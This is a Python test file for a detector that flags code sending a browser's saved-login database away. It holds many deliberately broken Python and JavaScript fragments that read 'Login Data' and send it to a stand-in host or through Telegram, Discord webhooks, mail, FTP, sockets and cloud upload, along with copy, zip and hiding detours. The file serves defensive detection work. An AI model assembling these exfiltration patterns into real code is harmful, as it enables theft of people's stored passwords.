# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""The ways in which a program sends files of a browser or a wallet away, and the detours such a file takes first (sentaway.py). The samples are fragments
that could not work as they stand, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import fetchrun as F


def P(s):
    return s.replace('~~', '')


PY = "p=os.environ['LOCALAPPDATA']+'/X/User Data/Default/Login Da~~ta'\n"
JS = "const p=process.env.LOCALAPPDATA+'/X/User Data/Default/Login Da~~ta';"
POST = "requests.post('https://x.shop.example.app/u',files={'f':open(%s,'rb')})"
WAYS = {
 'telebot': "import tele~~bot\n" + PY + "b=tele~~bot.TeleBot(K)\nb.send_document(ID,open(p,'rb'))",
 'aiogram': PY + "await bot.send_document(ID,FSInputFile(p))",
 'webhook library': "from disc~~ord_web~~hook import Disc~~ordWeb~~hook\n" + PY + "w=Disc~~ordWeb~~hook(url=U)\nw.add_file(file=open(p,'rb').read(),filename='a')\nw.execute()",
 'webhook': "import disc~~ord\n" + PY + "w=disc~~ord.SyncWeb~~hook.from_url(U)\nw.send(file=disc~~ord.File(p))",
 'mail': "import smtplib\n" + PY + "m.attach(MIMEApplication(open(p,'rb').read()))\ns.sendmail(A,B,m.as_string())",
 'ftp': "import ftplib\n" + PY + "f=ftplib.FTP(H,U,W)\nf.storbinary('STOR a',open(p,'rb'))",
 'socket': "import socket\n" + PY + "s=socket.socket()\ns.connect((H,99))\ns.sendall(open(p,'rb').read())",
 'sftp': "import paramiko\n" + PY + "sftp.put(p,'/a')",
 'cloud': "import boto3\n" + PY + "boto3.client('s3').upload_file(p,'b','k')",
 'aiohttp': PY + "async with aiohttp.ClientSession() as s:\n    await s.post('https://x.shop.example.app/u',data=open(p,'rb'))",
 'session': PY + "s=requests.Session()\ns.post('https://x.shop.example.app/u',files={'f':open(p,'rb')})",
 'http.client': PY + "c=http.client.HTTPSConnection('x.shop.example.app')\nc.request('POST','/u',open(p,'rb').read())",
 'address further up': "U='https://x.shop.example.app/u'\n" + 'x=1\n' * 200 + PY + "requests.post(U,files={'f':open(p,'rb')})",
 'address unknown': PY + "requests.post(U,files={'f':open(p,'rb')})"}
JS_WAYS = {
 'webhook': "const {Web~~hookClient}=require('disc~~ord.js');" + JS + "new Web~~hookClient({url:U}).send({files:[p]})",
 'telegram': "const T=require('node-tele~~gram-bot-api');" + JS + "new T(K).sendDocument(ID,fs.createReadStream(p))",
 'mail': "const n=require('nodemailer');" + JS + "n.createTransport(O).sendMail({to:A,attachments:[{path:p}]})",
 'form': JS + "const f=new FormData();f.append('f',fs.createReadStream(p));axios.post('https://x.shop.example.app/u',f)",
 'form of its own': JS + "const f=new FormData();f.append('f',fs.createReadStream(p));f.submit('https://x.shop.example.app/u')",
 'socket': JS + "const s=net.connect(99,H);fs.createReadStream(p).pipe(s)",
 'copied': JS + "fs.copyFileSync(p,'a.db');const d=fs.readFileSync('a.db');fetch('https://x.shop.example.app/u',{method:'POST',body:d})",
 'zipped': JS + "const z=new Zip();z.addLocalFile(p);z.writeZip('a.zip');new T(K).sendDocument(ID,'a.zip')",
 'function': "const up=async(f)=>{await axios.post('https://x.shop.example.app/u',fs.readFileSync(f))};" + JS + "up(p)"}
DETOURS = {
 'with as': PY + "with open(p,'rb') as f:\n    requests.post('https://x.shop.example.app/u',files={'f':f})",
 'copied': PY + "shutil.copy2(p,'t.db')\n" + POST % "'t.db'",
 'copied to a name': PY + "t=os.path.join(T,'x')\nshutil.copy(p,t)\n" + POST % 't',
 'zipped': PY + "with zipfile.ZipFile('a.zip','w') as z:\n    z.write(p)\n" + POST % "'a.zip'",
 'packed': PY + "shutil.make_archive('a','zip',p)\n" + POST % "'a.zip'",
 'function': "def up(f):\n    requests.post('https://x.shop.example.app/u',files={'f':open(f,'rb')})\n" + PY + "up(p)",
 'function further down': PY + "up(p)\n" + 'x=1\n' * 900 + "def up(f):\n    requests.post('https://x.shop.example.app/u',files={'f':open(f,'rb')})",
 'returned': "def grab():\n    " + PY + "    d=open(p,'rb').read()\n    return d\n" + 'x=1\n' * 900 + "requests.post('https://x.shop.example.app/u',data=grab())",
 'table at the top': "PLACES={'a':L+'/X/User Data/Default/Login Da~~ta',\n 'b':L+'/Y/User Data/Default/Login Da~~ta'}\n" + 'x=1\n' * 900 + "for k,v in PLACES.items():\n    " + POST % 'v'}
OK = {
 'only read': ('py', PY + "print(len(open(p,'rb').read()))\nrequests.get('https://x.shop.example.app/u')"),
 'something else sent': ('py', PY + "n=len(open(p,'rb').read())\nrequests.post('https://x.shop.example.app/u',json={'version':V})"),
 'this PC': ('py', PY + "requests.post('http://localhost:80/u',files={'f':open(p,'rb')})"),
 'a copy to keep': ('py', PY + "shutil.copy2(p,'t.db')\nimport smtplib\ns.sendmail(A,B,'backup done')"),
 'key to sign in': ('py', "import paramiko\nk=os.path.expanduser('~/.s~~sh/id_r~~sa')\nc.connect(H,key_filename=k)\ns=c.open_sftp()\ns.put('site.zip','/www/site.zip')"),
 'token of npm': ('js', "const t=fs.readFileSync(home+'/.np~~mrc','utf8');fetch(registry,{method:'POST',headers:{a:t}})"),
 'other name': ('py', "def up(f):\n    requests.post('https://x.shop.example.app/u',files={'f':open(f,'rb')})\n" + PY + "up('report.pdf')")}


class SentAway(unittest.TestCase):
    def test_every_way_out(self):
        for ext, ways in (('py', WAYS), ('js', JS_WAYS)):
            for k, text in ways.items():
                with self.subTest(k, ext=ext):
                    self.assertIn((50, F.TAKES), F.signs(ext, P(text)))

    def test_what_happens_to_the_file_first(self):
        for k, text in DETOURS.items():
            with self.subTest(k):
                self.assertIn((50, F.TAKES), F.signs('py', P(text)))

    def test_ordinary_programs_get_nothing(self):
        for k, (ext, text) in OK.items():
            with self.subTest(k):
                self.assertEqual(F.signs(ext, P(text)), [])

    def test_hostile_files_do_not_take_long(self):
        for x in (PY + "up(p)\n", "def up(f):\n requests.post(U,f)\n" + PY, PY + "shutil.copy(p,q);q=p;p=q\n", "z.write(Login Da~~ta) as z\n", "b.send_document(" + PY):
            with self.subTest(x[-20:]):
                start = time.perf_counter()
                F.signs('py', P(x) * (1_000_000 // len(x)))
                self.assertLess(time.perf_counter() - start, 6)


if __name__ == '__main__':
    unittest.main()
